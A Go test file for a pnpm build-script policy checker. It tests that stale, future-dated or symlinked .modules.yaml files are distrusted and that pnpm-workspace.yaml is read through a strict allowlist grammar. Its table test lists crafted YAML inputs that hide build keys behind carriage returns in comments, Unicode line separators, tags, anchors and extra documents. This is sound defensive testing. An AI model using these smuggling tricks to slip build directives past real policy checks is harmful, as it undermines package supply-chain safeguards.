func writePolicyDirT(t *testing.T, pkgJSON, workspace, ran string) (string, time.Time) {
	return writePolicyDir(t, pkgJSON, workspace, ran), time.Time{}
}

// M-2b': a .modules.yaml this install didn't write (older than the install
// start) is not trusted — the narrower pnpm ≥10 reading applies.
func TestPnpmPolicyIgnoresStaleModulesYAML(t *testing.T) {
	dir := writePolicyDir(t, `{}`, "", "9.15.0")
	if allow, _ := pnpmBuildPolicy(dir, time.Time{}); !allow("a") {
		t.Fatal("setup: fresh pnpm 9 should build all")
	}
	old := time.Now().Add(-time.Hour)
	os.Chtimes(filepath.Join(dir, "node_modules", ".modules.yaml"), old, old)
	if allow, _ := pnpmBuildPolicy(dir, time.Now().Add(-time.Minute)); allow("a") {
		t.Error("a .modules.yaml older than the install start was trusted")
	}
	if allow, _ := pnpmBuildPolicy(dir, old.Add(-time.Minute)); !allow("a") {
		t.Error("a .modules.yaml written after the install start was not trusted")
	}
}

// NEW-2: future-dated, symlinked, or written just before the install start
// (same second) → not trusted.
func TestModulesYAMLFreshnessStrict(t *testing.T) {
	start := time.Now().Add(-10 * time.Second).Truncate(time.Second).Add(500 * time.Millisecond)
	cases := map[string]func(t *testing.T, mod string){
		"future mtime": func(t *testing.T, mod string) {
			f := time.Now().Add(time.Hour)
			os.Chtimes(mod, f, f)
		},
		"same second, before start": func(t *testing.T, mod string) {
			b := start.Add(-200 * time.Millisecond)
			os.Chtimes(mod, b, b)
		},
		"symlink": func(t *testing.T, mod string) {
			real := filepath.Join(t.TempDir(), "m.yaml")
			os.WriteFile(real, []byte("packageManager: pnpm@9.0.0\n"), 0o644)
			os.Remove(mod)
			if err := os.Symlink(real, mod); err != nil {
				t.Skip(err)
			}
		},
	}
	for name, mutate := range cases {
		t.Run(name, func(t *testing.T) {
			dir := writePolicyDir(t, `{}`, "", "9.15.0")
			mutate(t, filepath.Join(dir, "node_modules", ".modules.yaml"))
			if allow, _ := pnpmBuildPolicy(dir, start); allow("a") {
				t.Error("untrustworthy .modules.yaml was trusted (pnpm 9 → builds all)")
			}
		})
	}
	dir := writePolicyDir(t, `{}`, "", "9.15.0")
	ok := start.Add(time.Second)
	os.Chtimes(filepath.Join(dir, "node_modules", ".modules.yaml"), ok, ok)
	if allow, _ := pnpmBuildPolicy(dir, start); !allow("a") {
		t.Error("a .modules.yaml written during the install was not trusted")
	}
}

// NEW-1: pnpm-workspace.yaml is read through an ALLOWLIST grammar. Valid but
// unusual YAML that could hide a build key must never let esbuild build (pnpm 9
// ran, so a missed never-list or a misread only-list would allow it).
func TestPnpmWorkspaceAllowlistGrammar(t *testing.T) {
	for name, ws := range map[string]string{
		"doc start + flow mapping":     "--- {neverBuiltDependencies: [esbuild]}\n",
		"whole doc indented":           "  neverBuiltDependencies:\n    - esbuild\n",
		"leading-space flow map":       " {neverBuiltDependencies: [esbuild]}\n",
		"unindented block item":        "neverBuiltDependencies:\n- esbuild\n",
		"flow list on next line":       "neverBuiltDependencies:\n  [esbuild]\n",
		"block scalar":                 "neverBuiltDependencies: >-\n  esbuild\n",
		"tagged list":                  "neverBuiltDependencies: !!seq [esbuild]\n",
		"anchored list":                "neverBuiltDependencies: &a [esbuild]\n",
		"quoted key":                   "\"neverBuiltDependencies\": [esbuild]\n",
		"key space colon":              "neverBuiltDependencies : [esbuild]\n",
		"second document":              "packages: [a]\n---\nonlyBuiltDependencies: [esbuild]\n",
		"tab indent":                   "neverBuiltDependencies:\n\t- esbuild\n",
		"scalar elsewhere":             "neverBuiltDependencies:\n  - esbuild\nnodeLinker: isolated\n",
		"nested map elsewhere":         "catalog:\n  react: ^18\nneverBuiltDependencies:\n  - esbuild\n",
		"unquoted @ item":              "neverBuiltDependencies:\n  - @x/esbuild\n",
		"alias item":                   "neverBuiltDependencies:\n  - *esb\n",
		"escaped quoted item":          "neverBuiltDependencies:\n  - \"es\\u0062uild\"\n",
		"no space after colon (only)":  "onlyBuiltDependencies:[evil]\n",
		"no space after colon (never)": "neverBuiltDependencies:[esbuild]\n",
		"bare CR in a comment":         "onlyBuiltDependencies: [esbuild] #\rneverBuiltDependencies: [esbuild]\n",
		"bare CR (pnpm <10)":           "packages: [a] #\rneverBuiltDependencies: [esbuild]\n",
		"NEL":                          "packages: [a] #\u0085neverBuiltDependencies: [esbuild]\n",
		"U+2028":                       "packages: [a] #\u2028neverBuiltDependencies: [esbuild]\n",
		"U+2029":                       "packages: [a] #\u2029neverBuiltDependencies: [esbuild]\n",
	} {
		allow, problem := pnpmBuildPolicy(writePolicyDir(t, `{}`, ws, "9.0.0"), time.Time{})
		if allow("esbuild") {
			t.Errorf("%s: esbuild allowed (problem=%q)", name, problem)
		}
	}
	// Inside the grammar it still reads normally.
	allow, problem := pnpmBuildPolicy(writePolicyDir(t, `{}`, "---\npackages:\n  - \"apps/*\"\nneverBuiltDependencies: [esbuild, 'core-js'] # no\n", "9.0.0"), time.Time{})
	if problem != "" || allow("esbuild") || allow("core-js") || !allow("other") {
		t.Errorf("in-grammar file: problem=%q esbuild=%v core-js=%v other=%v", problem, allow("esbuild"), allow("core-js"), allow("other"))
	}
}

// NEW-A: "key:[x]" is one plain scalar in YAML, not a key — refused, so it can
// neither grant (only) nor be silently dropped (never).
func TestPnpmKeyNeedsSpaceAfterColon(t *testing.T) {
	for _, ws := range []string{"onlyBuiltDependencies:[evil]\n", "neverBuiltDependencies:[esbuild]\n", "packages:#c\n"} {
		allow, problem := pnpmBuildPolicy(writePolicyDir(t, `{}`, ws, "10.0.0"), time.Time{})
		if problem == "" || allow("evil") || allow("esbuild") {
			t.Errorf("%q: problem=%q evil=%v esbuild=%v; want a problem, nothing allowed", ws, problem, allow("evil"), allow("esbuild"))
		}
	}
	if _, problem := pnpmBuildPolicy(writePolicyDir(t, `{}`, "onlyBuiltDependencies: [a]\npackages:\n  - x\n", "10.0.0"), time.Time{}); problem != "" {
		t.Errorf("valid spacing refused: %q", problem)
	}
}
